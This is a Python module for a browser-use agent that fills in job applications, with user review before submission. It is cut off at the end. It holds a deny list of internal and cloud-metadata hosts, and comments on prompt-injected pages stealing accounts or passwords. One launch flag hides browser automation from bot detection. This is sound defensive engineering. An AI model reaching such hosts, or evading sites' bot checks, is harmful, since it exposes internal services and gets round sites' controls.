"""
Autonomous job-application filling with browser-use (pinned to 0.11.x — see requirements.txt).

Flow: the agent fills the form and STOPS before the final submit → the user reviews it in the
live view (and can take over with clicks / typing) → 'submit' has a short follow-up agent click
the final button, 'done' means the user submitted it themselves, 'skip' abandons it.

browser-use 0.11 is CDP-native (no Playwright, no LangChain): LLMs must be its own
`browser_use` Chat* wrappers, and everything here talks to Chrome through the session's CDP client.
"""
import asyncio
import base64
import json
import logging
import os
import re
import shutil
import tempfile
import threading
import unicodedata
from typing import AsyncGenerator, Awaitable, Callable, Literal

from pydantic import BaseModel, Field

from . import azure_config, form_widgets, shared_browser

# browser-use's product telemetry (PostHog) and cloud sync are ON unless these say otherwise: every
# run would send the task prompt (the applicant's personal data), action history, visited URLs and
# final result to browser-use. Set before browser_use is imported or used: ProductTelemetry is a
# process-wide singleton that reads the flag once. This is the only module that imports browser_use.
os.environ.setdefault("ANONYMIZED_TELEMETRY", "false")
os.environ.setdefault("BROWSER_USE_CLOUD_SYNC", "false")

logger = logging.getLogger("windrush.browser_agent")

_BACKEND = os.environ.get("LLM_BACKEND", "ollama").lower()
_OLLAMA_HOST  = os.environ.get("OLLAMA_HOST",  "http://ollama:11434")
_OLLAMA_MODEL = os.environ.get("OLLAMA_MODEL", "qwen3.5:4b")
# Visible output budget per agent step (the claude backend's max_tokens). A measured step — fill a
# made-up application form, strict JSON-schema output — used 353 tokens at reasoning effort 'low'.
_STEP_OUTPUT_TOKENS = 4096

# Viewport the agent browses at. BrowserView.tsx maps clicks on the live frame onto these
# exact dimensions (BROWSER_W / BROWSER_H) — keep the two in sync.
VIEWPORT = {"width": 1280, "height": 800}

# browser-use defaults to 500 steps; cap the LLM spend per application.
_MAX_FILL_STEPS = 40
_MAX_SUBMIT_STEPS = 4
# An unattended fill (autopilot) that takes longer than this is stopped: forty steps of a model that has stopped
# answering would otherwise hold autopilot for two hours.
_UNATTENDED_FILL_S = 15 * 60
# The fill agent's final summary, shown to the user during review (bounded: it's LLM output).
_MAX_NOTES_CHARS = 2000
# Shown in place of the job-site password in agent text sent to the client (see _redact).
_REDACTED = "••••••••"

# Navigation the agent's browser must never reach: it runs inside the api container, next to
# the internal services. Raw-IP URLs are blocked separately (BrowserProfile.block_ip_addresses).
# 'http*://' because browser-use patterns without a scheme only match https.
_BLOCK_IP_ADDRESSES = True
_PROHIBITED_HOSTS = [
    f"http*://{h}" for h in (
        "localhost", "*.localhost", "host.docker.internal", "metadata.google.internal",
        # docker-compose service names (see docker-compose.yml)
        "api", "frontend", "nginx", "ollama",
    )
]

# How long the review / takeover phase waits for the user's next command. Must stay under
# nginx's proxy_read_timeout (600s) for /api/apply, which sees no bytes while we wait.
_INPUT_TIMEOUT_S = 300
_WATCH_S = 3          # in the review, how often the page is read for a confirmation the user brought about

try:
    from browser_use import Agent, BrowserProfile, BrowserSession
    from browser_use.actor.page import Page as _ActorPage
    from browser_use.agent.views import ActionResult
    from browser_use.dom.views import NodeType
    from browser_use.tools.service import Tools
    from browser_use.utils import match_url_with_domain_pattern

    BROWSER_USE_AVAILABLE = True
except ImportError:
    BROWSER_USE_AVAILABLE = False


# Typed values the agent couldn't see. browser-use's page snapshot shows an input's value from its accessibility
# node's properties, else its value attribute — never from the node's own `value`, which is where Chrome puts
# what's typed. A box whose page doesn't mirror the attribute (Greenhouse's intl-tel-input phone box) showed blank
# after fill_fields filled it, and the agent typed the number again for ten steps. Chrome reports a password
# box's value as dots, so no password reaches the snapshot.
_TYPED_ROLES = {"textbox", "searchbox", "spinbutton"}


def _show_typed_values() -> None:
    from browser_use.dom.service import DomService
    from browser_use.dom.views import EnhancedAXProperty

    original = DomService._build_enhanced_ax_node
    if getattr(original, "_shows_typed_values", False):
        return

    def build(self, ax_node):
        node = original(self, ax_node)
        value = (ax_node.get("value") or {}).get("value")
        if node.role in _TYPED_ROLES and isinstance(value, str) and value.strip(" •*") \
                and not any(p.name in ("value", "valuetext") for p in node.properties or []):
            node.properties = [*(node.properties or []), EnhancedAXProperty(name="value", value=value)]
        return node

    build._shows_typed_values = True
    DomService._build_enhanced_ax_node = build


if BROWSER_USE_AVAILABLE:
    _show_typed_values()
    shared_browser.install_upload_fix()
    shared_browser.install_quiet_blank_tabs()


# ── Keeping the job-site password out of the logs ───────────────────────────
# browser-use logs action params, results and errors AFTER putting the real value in (e.g. its
# "Final Result:" line). Each run registers its password for as long as it runs; a filter masks every
# registered one in records from these logger trees: browser-use, its event bus and CDP client, ours.
_MASKED_LOGGERS = ("browser_use", "bubus", "cdp_use", "windrush")
_MASK = "<sensitive>"
_secret_refs: dict[str, int] = {}       # password → number of runs using it (two users can share one)
_secret_variants: tuple[str, ...] = ()  # what gets masked; replaced whole, so any thread can read it
_secrets_lock = threading.Lock()


def _set_secret_variants() -> None:
    global _secret_variants
    variants = set()
    for secret in _secret_refs:
        # as written raw, inside a repr() and inside JSON (escaped quotes / backslashes / non-ASCII)
        variants.update({secret, repr(secret)[1:-1], json.dumps(secret)[1:-1]})
    # Longest first, so a secret that contains another one is masked whole.
    _secret_variants = tuple(sorted(variants, key=len, reverse=True))


def _register_secret(secret: str) -> None:
    if secret:
        with _secrets_lock:
            _secret_refs[secret] = _secret_refs.get(secret, 0) + 1
            _set_secret_variants()


def _unregister_secret(secret: str) -> None:
    if secret:
        with _secrets_lock:
            if _secret_refs.get(secret, 0) > 1:
                _secret_refs[secret] -= 1
            else:
                _secret_refs.pop(secret, None)
            _set_secret_variants()


def _mask_secrets(text: str) -> str:
    for secret in _secret_variants:
        text = text.replace(secret, _MASK)
    return text


class _SecretMaskFilter(logging.Filter):
    """Masks every registered password in a record's message (msg % args) and traceback text."""

    _prefixes = tuple(f"{name}." for name in _MASKED_LOGGERS)
    _tb_formatter = logging.Formatter()

    def filter(self, record: logging.LogRecord) -> bool:
        if not _secret_variants or not (record.name in _MASKED_LOGGERS or record.name.startswith(self._prefixes)):
            return True
        try:
            message = record.getMessage()
        except Exception:
            return True  # a malformed record: let logging report it as it normally would
        masked = _mask_secrets(message)
        if masked != message:
            record.msg, record.args = masked, ()
        if record.exc_info:
            # Formatters reuse a cached exc_text, so a masked one is what every handler prints.
            text = record.exc_text or self._tb_formatter.formatException(record.exc_info)
            masked_tb = _mask_secrets(text)
            if masked_tb != text:
                record.exc_text = masked_tb
        if record.stack_info:
            record.stack_info = _mask_secrets(record.stack_info)
        return True


def _install_secret_mask() -> None:
    """
    Apply the filter as each record is created (the log record factory), so it holds whatever
    handlers are attached — browser-use's own console handler, uvicorn's, pytest's — and for child
    loggers too: a filter on a logger never sees records propagated up from its children.
    """
    previous = logging.getLogRecordFactory()
    if getattr(previous, "masks_secrets", False):
        return
    mask = _SecretMaskFilter()

    def factory(*args, **kwargs):
        record = previous(*args, **kwargs)
        mask.filter(record)
        return record

    factory.masks_secrets = True
    logging.setLogRecordFactory(factory)


_install_secret_mask()


def _make_browser_llm():
    """The browser-use chat model for the configured backend (its own wrappers, not LangChain)."""
    if _BACKEND == "groq":
        from browser_use import ChatGroq
        # Same model as the main agent. browser-use drives Groq via json_schema output, so this
        # must be a model listed in browser_use.llm.groq.chat.JsonSchemaModels (llama-4-scout is).
        return ChatGroq(
            model=os.environ.get("GROQ_MODEL", "meta-llama/llama-4-scout-17b-16e-instruct"),
            api_key=os.environ.get("GROQ_API_KEY", ""),
        )
    if _BACKEND == "claude":
        from browser_use import ChatAnthropic
        return ChatAnthropic(
            model=os.environ.get("ANTHROPIC_MODEL", "claude-sonnet-4-6"),
            api_key=os.environ.get("ANTHROPIC_API_KEY", ""),
            max_tokens=_STEP_OUTPUT_TOKENS,
            timeout=120.0,
        )
    if _BACKEND == "azure":
        from browser_use import ChatAzureOpenAI
        cfg = azure_config.load()
        return ChatAzureOpenAI(
            model=cfg.deployment,
            azure_deployment=cfg.deployment,
            azure_endpoint=cfg.endpoint,
            api_key=cfg.api_key,
            api_version=cfg.api_version,
            # Chat Completions (works for this deployment); 'auto' only switches for codex models.
            use_responses_api=False,
            # A reasoning model 400s on any of these, and ChatOpenAI sends temperature=0.2 and
            # frequency_penalty=0.3 by default (it only drops them for model names on its own list).
            temperature=None,
            frequency_penalty=None,
            top_p=None,
            # Listing the deployment as a reasoning model is what makes browser-use send reasoning_effort.
            reasoning_models=[cfg.deployment],
            reasoning_effort=cfg.reasoning_effort,
            # Sent as max_completion_tokens (never max_tokens), which hidden reasoning also counts against.
            max_completion_tokens=_STEP_OUTPUT_TOKENS + cfg.reasoning_headroom,
        )
    from browser_use import ChatOllama
    return ChatOllama(model=_OLLAMA_MODEL, host=_OLLAMA_HOST)


async def _screenshot_b64(browser_session) -> str:
    """JPEG of the agent-focused tab, base64-encoded ('' if the browser isn't available)."""
    try:
        jpeg = await browser_session.take_screenshot(format="jpeg", quality=60)
        return base64.b64encode(jpeg).decode()
    except Exception:
        return ""


def _has_page(browser_session) -> bool:
    return bool(getattr(browser_session, "agent_focus_target_id", None))


def _devtools_http(cdp: str, path: str) -> bytes:
    import urllib.request
    with urllib.request.urlopen(cdp.rstrip("/") + path, timeout=5) as resp:
        return resp.read()


def _page_targets(cdp: str) -> set[str]:
    """Ids of the tabs open in the browser at `cdp` (its DevTools HTTP list); empty when it can't be read."""
    try:
        return {t["id"] for t in json.loads(_devtools_http(cdp, "/json/list")) if t.get("type") == "page"}
    except Exception as exc:
        logger.debug("couldn't list the shared browser's tabs: %s", exc)
        return set()


async def _agent_tabs(browser_session, before: set[str], seen: set[str]) -> set[str]:
    """
    In the shared browser, the tabs the agent worked in (`seen`, and the one it is on) and any window they opened (a
    sign-in popup), never a tab that was open before the run: those are the user's.
    """
    mine = ({*seen, browser_session.agent_focus_target_id} - before) - {None}
    try:
        # Bounded: when the run is closed as its event loop shuts down, the CDP connection's reader is already
        # cancelled and a reply never comes.
        targets = (await asyncio.wait_for(browser_session.cdp_client.send.Target.getTargets(), 5))["targetInfos"]
        for t in targets:
            if t.get("type") == "page" and t.get("openerId") in mine and t["targetId"] not in before:
                mine.add(t["targetId"])
    except Exception as exc:
        logger.debug("couldn't look for windows the agent opened: %s", exc)
    return mine


_TAB_CLOSE_S = 5.0   # how long to wait for the agent's closed tabs to go


async def _close_tabs(cdp: str, tabs: set[str]) -> None:
    """Closes `tabs` in the shared browser over its DevTools HTTP endpoint, which works without the run's CDP
    connection: close them after letting go of the browser, as a session still connected when its tab closes opens a
    blank one in its place. The browser answers "Target is closing" before a tab has gone (measured: up to 0.6 s), so
    this waits until they have, for up to `_TAB_CLOSE_S`: a page can hold its tab open by asking "Leave site?"."""
    closing = set()
    for target_id in tabs:
        try:
            await asyncio.to_thread(_devtools_http, cdp, f"/json/close/{target_id}")
            closing.add(target_id)
        except Exception as exc:
            logger.debug("couldn't close the agent's tab: %s", exc)
    loop = asyncio.get_running_loop()
    deadline = loop.time() + _TAB_CLOSE_S
    while closing and (closing := closing & await asyncio.to_thread(_page_targets, cdp)):
        if loop.time() > deadline:
            logger.warning("%d of the agent's tabs still open %.0f s after closing them", len(closing), _TAB_CLOSE_S)
            return
        await asyncio.sleep(0.05)


def _redact(text: str, secret: str) -> str:
    """`text` with every occurrence of `secret` masked. browser-use swaps <secret>job_password</secret>
    for the real value in everything the agent does — its own `done` text included — so agent text
    goes through here before it reaches the client (and before any truncation, which could cut the
    password in half and leave a prefix showing)."""
    return text.replace(secret, _REDACTED) if secret else text


def _push_frame(frame_queue: asyncio.Queue, frame_b64: str):
    """Drop oldest frame if full, then push newest."""
    if frame_queue.full():
        try:
            frame_queue.get_nowait()
        except asyncio.QueueEmpty:
            pass
    try:
        frame_queue.put_nowait(frame_b64)
    except asyncio.QueueFull:
        pass


async def _cdp_screencaster(browser_session, frame_queue: asyncio.Queue):
    """
    Stream CDP Page.screencast frames from whichever tab currently has agent focus.
    Chrome pushes JPEGs (no screenshot polling); we only poll cached session state to
    notice focus changes and move the screencast to the new tab. Mirrors browser-use's own
    RecordingWatchdog, which is inactive here because we don't enable video recording.
    """
    current: dict = {"session_id": None}
    registered = False
    ack_tasks: set[asyncio.Task] = set()

    async def _ack(frame_session_id: int, session_id: str | None):
        try:
            await browser_session.cdp_client.send.Page.screencastFrameAck(
                params={"sessionId": frame_session_id}, session_id=session_id,
            )
        except Exception:
            pass

    def on_frame(event, session_id):
        # Synchronous: the CDP reader awaits handlers inline, so the ack runs as its own task.
        if session_id == current["session_id"] and event.get("data"):
            _push_frame(frame_queue, event["data"])
        task = asyncio.create_task(_ack(event["sessionId"], session_id))
        ack_tasks.add(task)
        task.add_done_callback(ack_tasks.discard)

    try:
        while True:
            try:
                if _has_page(browser_session):
                    if not registered:
                        browser_session.cdp_client.register.Page.screencastFrame(on_frame)
                        registered = True
                    cdp_session = await browser_session.get_or_create_cdp_session(focus=False)
                    if cdp_session.session_id != current["session_id"]:
                        old = current["session_id"]
                        current["session_id"] = cdp_session.session_id
                        if old:
                            try:
                                await browser_session.cdp_client.send.Page.stopScreencast(session_id=old)
                            except Exception:
                                pass  # the old tab may already be gone
                        await cdp_session.cdp_client.send.Page.startScreencast(
                            params={"format": "jpeg", "quality": 60,
                                    "maxWidth": VIEWPORT["width"], "maxHeight": VIEWPORT["height"],
                                    "everyNthFrame": 1},
                            session_id=cdp_session.session_id,
                        )
            except Exception as exc:
                logger.debug("screencast attach failed: %s", exc)
                current["session_id"] = None  # retry on the next tick
            await asyncio.sleep(0.5)
    finally:
        if current["session_id"]:
            try:
                await browser_session.cdp_client.send.Page.stopScreencast(session_id=current["session_id"])
            except Exception:
                pass


_NOTHING = object()    # no instruction yet
DONE_COMMANDS = {"submit", "done", "skip", "cancel", "abort"}
# Subset of DONE_COMMANDS that mean "the application went in" (vs. abandoned).
SUBMIT_COMMANDS = {"submit", "done"}


async def _focused_page(browser_session):
    """Actor Page for the agent-focused tab, reusing its existing CDP session."""
    cdp_session = await browser_session.get_or_create_cdp_session(focus=False)
    return _ActorPage(browser_session, cdp_session.target_id, session_id=cdp_session.session_id), cdp_session


async def _run_user_command(browser_session, cmd: dict) -> None:
    """Replay one takeover input (from BrowserView.tsx) onto the focused tab via CDP."""
    page, cdp_session = await _focused_page(browser_session)
    kind = cmd.get("type", "")
    if kind == "click":
        tabs_before = len(browser_session.get_page_targets())
        await (await page.mouse).click(int(float(cmd["x"])), int(float(cmd["y"])))
        await asyncio.sleep(0.8)
        # Follow a tab the click opened (e.g. "Apply on company site").
        if len(browser_session.get_page_targets()) > tabs_before:
            new_tab = await browser_session.get_most_recently_opened_target_id()
            await browser_session.get_or_create_cdp_session(new_tab, focus=True)
    elif kind == "type":
        await _insert_text(browser_session, cdp_session, str(cmd.get("text", "")))
    elif kind == "key":
        await page.press(str(cmd.get("key", "Enter")))
        await asyncio.sleep(0.4)
    elif kind == "scroll":
        await (await page.mouse).scroll(delta_y=int(float(cmd.get("delta", 300))))
        await asyncio.sleep(0.3)


async def _insert_text(browser_session, cdp_session, text: str) -> None:
    await browser_session.cdp_client.send.Input.insertText(params={"text": text}, session_id=cdp_session.session_id)
    await asyncio.sleep(0.2)


async def _interactive_session(
    browser_session,
    instruction_queue: asyncio.Queue,
    intro_action: str,
    intro_reason: str,
    on_submit: Callable[[], Awaitable[tuple[bool, str]]],
    notes: str = "",
    questions: list[dict] | None = None,
    on_answers: Callable[[list[dict]], Awaitable[dict]] | None = None,
) -> AsyncGenerator[dict, None]:
    """
    Hand control to the user until they finish. Commands (from BrowserView.tsx):
      JSON {type: click|type|key|scroll} → replayed onto the page via CDP
      'submit' → a short agent clicks the final submit button (submitted if it confirms)
      'done'   → the user submitted it themselves: checked on the page first, and a form that still looks unsent
                 (its submit button there, nothing confirming it) is only marked sent on a second 'done
      'skip' / 'cancel' / 'abort' → abandon (not submitted)
      JSON {type: answers, answers: [{question, answer, kind, options}]} → `on_answers` puts the answers the
        user gave in the review on the form; its result ({action, notes, questions}) is the next event
      any other text → typed into the focused field
    `notes` (the agent's own summary) and `questions` (what answer_questions answered) ride on the first
    event only; the UI keeps them for the review. While it waits, the page is read every _WATCH_S seconds: when the
    user sends the form themselves (on the page, in their own browser) and it confirms that, the review ends as sent.
    A send the page confirmed carries `confirmed: True` and what the page said.
    """
    def interactive(action: str, reason: str, screenshot: str) -> dict:
        return {"action": action, "screenshot": screenshot or None, "blocked": True,
                "reason": reason, "done": False, "interactive": True}

    # What the page says before anyone sends it, read before the user can act on the review: a confirmation is
    # only one that appears after this.
    unsent = await _page_after_submit(browser_session)
    intro = interactive(intro_action, intro_reason, await _screenshot_b64(browser_session))
    if notes:
        intro["notes"] = notes
    if questions:
        intro["questions"] = questions
    yield intro
    again = "Click the screenshot or type below. 'submit' sends it, 'done' if you submitted it yourself, 'skip' cancels."
    warned = False          # 'done' on a form that still looks unsent: said once, then taken at the user's word

    async def sent(line: str) -> dict:
        return {"action": f'Sent: the page says "{line}"', "screenshot": await _screenshot_b64(browser_session) or None,
                "blocked": False, "reason": None, "done": True, "submitted": True, "confirmed": True,
                "confirmation": line}

    loop = asyncio.get_running_loop()
    while True:
        raw, idle_until = _NOTHING, loop.time() + _INPUT_TIMEOUT_S
        while raw is _NOTHING:
            try:
                raw = await asyncio.wait_for(instruction_queue.get(), timeout=_WATCH_S)
            except asyncio.TimeoutError:
                if loop.time() > idle_until:
                    yield {"action": "Session timed out", "screenshot": None, "blocked": False, "reason": None,
                           "done": True}
                    return
                if unsent is not None:
                    line = _confirmation(unsent, await _page_after_submit(browser_session))
                    if line:
                        yield await sent(line)
                        return

        cmd: dict | None = None
        try:
            parsed = json.loads(raw)
            if isinstance(parsed, dict) and "type" in parsed:
                cmd = parsed
        except (json.JSONDecodeError, TypeError):
            pass
        word = (cmd.get("type", "") if cmd else str(raw)).strip().lower()

        if word == "answers" and cmd is not None and on_answers is not None:
            answers = _review_answers(cmd.get("answers"))
            if not answers:
                yield interactive("There were no answers to fill in", again, await _screenshot_b64(browser_session))
                continue
            count = f"{len(answers)} answer{'' if len(answers) == 1 else 's'}"
            yield {"action": f"Filling in your {count}…", "screenshot": None, "blocked": False, "reason": None,
                   "done": False}
            update = await on_answers(answers)
            event = interactive(update.get("action", f"Filled in your {count}"), again,
                                await _screenshot_b64(browser_session))
            event.update({k: update[k] for k in ("notes", "questions") if k in update})
            yield event
            continue

        if word == "submit":
            yield {"action": "Submitting the application…", "screenshot": None, "blocked": False,
                   "reason": None, "done": False}
            ok, detail = await on_submit()
            if ok:
                yield {"action": f"Application submitted{': ' + detail if detail else ''}",
                       "screenshot": await _screenshot_b64(browser_session) or None,
                       "blocked": False, "reason": None, "done": True, "submitted": True}
                return
            event = interactive(
                f"Couldn't confirm the submission{': ' + detail if detail else ''}",
                "Click the submit button on the screenshot yourself, then type 'done' — or 'skip' to cancel.",
                await _screenshot_b64(browser_session),
            )
            event["warning"] = ("Couldn't confirm it was sent: nothing on the page says it went in. Send it on the "
                                "page and Windrush will see it, or press Skip.")
            yield event
            continue

        if word in SUBMIT_COMMANDS:
            after = await _page_after_submit(browser_session)
            line = _confirmation(unsent, after) if unsent is not None else ""
            if line:
                yield await sent(line)
                return
            if after is not None and after.get("button") and not warned:
                warned = True
                event = interactive(
                    "The form still looks unsent: its submit button is there and nothing on the page says it went in",
                    "Send it on the page and Windrush will see it, or press Done again to mark it sent anyway.",
                    await _screenshot_b64(browser_session))
                event["warning"] = f"{event['action']}. {event['reason']}"
                yield event
                continue

        if word in DONE_COMMANDS:
            if word in SUBMIT_COMMANDS:
                yield {"action": "Marked as submitted by you", "screenshot": None, "blocked": False,
                       "reason": None, "done": True, "submitted": True}
            else:
                yield {"action": "Cancelled by user", "screenshot": None, "blocked": False, "reason": None, "done": True,
                       "cancelled": True}
            return

        # What the user types can be a password (e.g. a login the agent handed over): it is never
        # echoed back or logged, only its length.
        what = word if cmd else f"{len(str(raw))} character{'' if len(str(raw)) == 1 else 's'}"
        try:
            if cmd:
                await _run_user_command(browser_session, cmd)
                label = f"Executed: {word}"
            else:
                _, cdp_session = await _focused_page(browser_session)
                await _insert_text(browser_session, cdp_session, str(raw))
                label = f"Typed {what}"
        except Exception as exc:
            logger.warning("takeover input (%s) failed: %s", what, exc)
            label = f"That didn't work ({exc}) — try again"
        yield interactive(label, again, await _screenshot_b64(browser_session))


def _build_task(job_url: str, persona: dict, cover_letter: str,
                job_email: str, job_password: str, cv_path: str, cover_letter_path: str = "",
                can_hand_over: bool = False) -> str:
    lines = []
    if job_email:
        # The real password is never in the prompt: browser-use substitutes the placeholder at
        # input time (Agent sensitive_data, scoped to the job site — see _credential_scope).
        password_hint = " password=<secret>job_password</secret>" if job_password else ""
        lines.append(f"If asked to log in, use: email={job_email}{password_hint}")
    if cv_path:
        lines.append(f"If asked to upload a CV/resume, upload the file at: {cv_path}")

    core = persona.get("core_info", {})

    profile_lines = []
    full_name = f"{core.get('first_name', '')} {core.get('last_name', '')}".strip()
    if full_name: profile_lines.append(f"Full name: {full_name}")
    if core.get("preferred_name"): profile_lines.append(f"Preferred name: {core['preferred_name']}")
    if core.get("dob"): profile_lines.append(f"Date of Birth: {core['dob']}")
    if core.get("email") or job_email: profile_lines.append(f"Email: {core.get('email') or job_email}")
    if core.get("phone"): profile_lines.append(f"Phone: {core['phone']}")
    
    address = ", ".join(filter(None, [
        core.get("address_line_1"), core.get("city"), core.get("postcode"), core.get("country")
    ]))
    if address: profile_lines.append(f"Address: {address}")
    
    if core.get("linkedin"): profile_lines.append(f"LinkedIn: {core['linkedin']}")
    if core.get("github"): profile_lines.append(f"GitHub: {core['github']}")
    if core.get("twitter"): profile_lines.append(f"Twitter/X: {core['twitter']}")
    if core.get("portfolio"): profile_lines.append(f"Portfolio/Website: {core['portfolio']}")
    if core.get("orcid"): profile_lines.append(f"ORCID iD: {core['orcid']}")
    # Visas, nationality, clearance and every other screening fact go through answer_questions, so each
    # answer on the form is recorded with where it came from.

    # Certifications
    for cert in persona.get("certifications", []):
        profile_lines.append(
            f"Certification: {cert.get('name', '')} from {cert.get('issuing_organization', '')}. "
            f"Credential ID: {cert.get('credential_id', '')}. URL: {cert.get('credential_url', '')}"
        )

    # Categorized Skills
    skills_lines = []
    for cat in persona.get("skills", []):
        skills_lines.append(f"{cat.get('category', 'Uncategorized')}: {', '.join(cat.get('skills', []))}")
    if skills_lines:
        profile_lines.append("Skills - " + " | ".join(skills_lines))

    # All education entries
    for edu in persona.get("education", []):
        status = "Ongoing" if edu.get("is_currently_enrolled") else edu.get("end_date", "Present")
        profile_lines.append(
            f"Education: {edu.get('degree', '')} at {edu.get('institution', '')} "
            f"({edu.get('start_date', '')} to {status}). Grade: {edu.get('grade', '')}"
        )
    # Experience
    for exp in persona.get("history", [])[:5]:
        status = "Present" if exp.get("is_current") else exp.get("end_date", "")
        profile_lines.append(
            f"Experience: {exp.get('title', '')} at {exp.get('employer', '')} "
            f"({exp.get('start_date', '')} to {status}). "
            f"Achievements: {', '.join(exp.get('achievements', []))}. Metrics: {exp.get('metrics', '')}"
        )
    
    # Projects
    for proj in persona.get("projects", []):
        status = "Ongoing" if proj.get("is_ongoing") else "Completed"
        profile_lines.append(
            f"Project: {proj.get('name', '')} ({status}). Problem: {proj.get('problem_solved', '')}. "
            f"Outcomes: {proj.get('outcomes', '')}. URL: {proj.get('url', '')}"
        )

    creds_block = "\n".join(lines)
    profile_block = "\n".join(profile_lines)
    task = f"Apply for the job at: {job_url}"
    if creds_block:
        task += f"\n\n{creds_block}"
    if profile_block:
        task += f"\n\nApplicant details:\n{profile_block}"

    task += (
        "\n\nQuestions: the details above are for the form's name, contact, education and employment fields that "
        "have a plain label, like a School or Degree box. A field whose label is a question is one of the questions "
        "below, even when it asks about education or work. For every question (right to work, visas and sponsorship, nationality, notice period, salary, "
        "availability, preferences, equality monitoring, consent and declarations, and any question that asks "
        "for a written answer) call answer_questions first, with all of the page's questions in one call: each "
        "label exactly as the form shows it, with its field's index, and its options if you can see them. It "
        "fills in what it can itself and says which are done: leave those alone, and fill in only the ones it "
        "says it couldn't, exactly as it says. Never answer one of these questions yourself, and leave blank every "
        "question it says to leave blank: those are facts only the candidate can give. Do NOT guess."
        "\n\nFill the applicant details with fill_fields, as many fields as you can in one call: it handles "
        "dropdowns, searchable dropdowns (give a city as 'City, Country') and checkboxes, and checks each field "
        "took. A field it reports as filled is done: don't type it again. When it can't fill a field, carry on "
        "with the rest of the form and list that field under 'Needs your input'. For a phone number with its own "
        "country / dial-code dropdown, choose the country there and give the number without the country code. "
        "Once the application form is showing, don't click 'Apply' again: it can reset the form. Never pick an "
        "answer to a question by clicking its option or typing it yourself: questions go through answer_questions."
    )

    if persona.get("custom_directives"):
        task += f"\n\nCustom Directives to follow: {persona['custom_directives']}"

    if cover_letter_path:
        task += (f"\n\nCover letter: if the form takes it as a file (an upload / attach option), upload the file at: "
                 f"{cover_letter_path}")
    if cover_letter.strip():
        # The model never re-types the letter: paste_cover_letter puts the exact text in, in one step.
        task += ("\n\nIf the form only has a text box for the cover letter (open any 'Enter manually' option first), "
                 "fill it with the paste_cover_letter action, giving the box's index. Never type the letter yourself.")
    if can_hand_over:
        task += ("\n\nSome things are the candidate's to do, never yours: a check that you're a person (a CAPTCHA, an "
                 "'I'm not a robot' box, a picture puzzle), a code sent to their email or phone, a sign-in you have no "
                 "password for or whose password was refused, and signing in with Google, LinkedIn or another "
                 "account. Don't try them: call hand_over_to_user, and when it returns, look at the page again and "
                 "carry on with the form.")
    else:
        task += ("\n\nNever try to get past a check that you're a person (a CAPTCHA, an 'I'm not a robot' box, a "
                 "picture puzzle) or a code sent to the candidate's email or phone: call done with success=false and "
                 "say what the page wants.")
    task += (
        "\n\nFill in the application completely: every required field, plus optional ones you have an answer for "
        "(leave optional fields blank if you don't). Logging in, creating an account, uploading the CV and moving "
        "between steps of a multi-page form with 'Next'/'Continue' are all fine."
        "\n\nIMPORTANT — DO NOT SUBMIT. Never click the FINAL button that sends the application "
        "(e.g. 'Submit', 'Submit application', 'Apply', 'Send application', 'Finish'). The candidate reviews the "
        "filled form and submits it themselves. As soon as the only thing left is that final submission, stop and "
        "call done with success=true. In the done text, start with 'Needs your input: ...' (one question per line) "
        "if you left any question unanswered, then summarise what you filled and anything you were unsure about. "
        "Fields left blank for the candidate (questions answer_questions said to leave blank, or a field you "
        "couldn't fill and listed, even a required one) don't stop it being done: that is still success=true. "
        "Only if you cannot get through the form (blocked, a page error, a page you can't move on from to the "
        "next), call done with success=false and "
        "say why, again starting with 'Needs your input: ...' for anything the candidate must answer."
    )
    return task


_SUBMIT_TASK = (
    "The job application form on the current page has already been filled in and the candidate has reviewed "
    "and approved it. Click the button that submits the application (e.g. 'Submit', 'Submit application', "
    "'Apply', 'Send'). Do NOT change any field and do NOT navigate elsewhere. After clicking, check the page: "
    "call done with success=true only if it confirms the application was received/submitted; otherwise call done "
    "with success=false and quote any error or validation message shown."
)


# Where the agent must not go in the SHARED browser, which holds the user's own sign-ins: their inbox
# (a code or a reset link in it would let a prompt-injected page take an account), and LinkedIn, whose
# terms ban AI agents that act on the site; the user applies there by hand.
_SHARED_PROHIBITED_HOSTS = [
    f"http*://{h}" for h in (
        "mail.google.com", "outlook.live.com", "outlook.office.com", "outlook.office365.com",
        "mail.yahoo.com", "mail.proton.me", "*.icloud.com",
        "linkedin.com", "*.linkedin.com",
    )
]


def _browser_profile() -> "BrowserProfile":
    attach = shared_browser.cdp_url()
    if attach:
        # The user's own visible browser: no launch flags (nothing to hide), no viewport override (it would
        # resize the user's window), and keep_alive so that ending a run never closes it.
        return BrowserProfile(
            cdp_url=attach,
            headless=False,
            keep_alive=True,
            block_ip_addresses=_BLOCK_IP_ADDRESSES,
            prohibited_domains=_PROHIBITED_HOSTS + _SHARED_PROHIBITED_HOSTS,
            enable_default_extensions=False,
        )
    return BrowserProfile(
        headless=True,
        keep_alive=True,  # keep the browser after agent.run() for review / takeover / submit
        viewport=VIEWPORT,
        device_scale_factor=1,
        block_ip_addresses=_BLOCK_IP_ADDRESSES,
        prohibited_domains=_PROHIBITED_HOSTS,
        enable_default_extensions=False,
        args=[
            "--no-sandbox",
            "--disable-dev-shm-usage",
            "--disable-blink-features=AutomationControlled",
            "--disable-extensions",
            # Hardware / performance
            "--disable-gpu",
            "--js-flags=--max-old-space-size=512",
        ],
    )


def _browser_session() -> "BrowserSession":
    """A session on _browser_profile(). An attached browser's address goes to the session itself too: browser-use
    takes a session given none as one it launched (is_local), which uploads by a path the shared browser can't open
    and, when stopped, forgets the address."""
    cdp = shared_browser.cdp_url()
    if cdp:
        return BrowserSession(browser_profile=_browser_profile(), cdp_url=cdp, is_local=False)
    return BrowserSession(browser_profile=_browser_profile())


def _drop_temp_profile(browser_session: "BrowserSession") -> None:
    """browser-use gives every session without a profile folder a temporary one, which it never removes: about 10 MB
    a run in the hidden browser (an empty folder in the user's). Only that temporary folder is removed."""
    path = getattr(getattr(browser_session, "browser_profile", None), "user_data_dir", None)
    if path and os.path.basename(str(path)).startswith("browser-use-user-data-dir-"):
        shutil.rmtree(path, ignore_errors=True)


def _credential_scope(job_url: str) -> str | None:
    """
    browser-use domain pattern the job-site password may be typed into: the job URL's host and
    its subdomains, HTTPS only. A login on a different domain (e.g. an external ATS) won't get
    the secret — the agent hands over and the user types it — which is the point: a
    prompt-injected page elsewhere can't get it typed into an attacker's form.
    """
    from urllib.parse import urlparse
    host = (urlparse(job_url).hostname or "").lower()
    host = host.removeprefix("www.")
    return f"https://*.{host}" if host else None


def _secret_keys(sensitive_data: dict) -> set[str]:
    keys: set[str] = set()
    for key, value in sensitive_data.items():
        if isinstance(value, dict):   # {domain pattern: {key: value}}
            keys.update(value)
        else:                         # legacy {key: value}
            keys.add(key)
    return keys


def _carries_secret(value, keys: set[str]) -> bool:
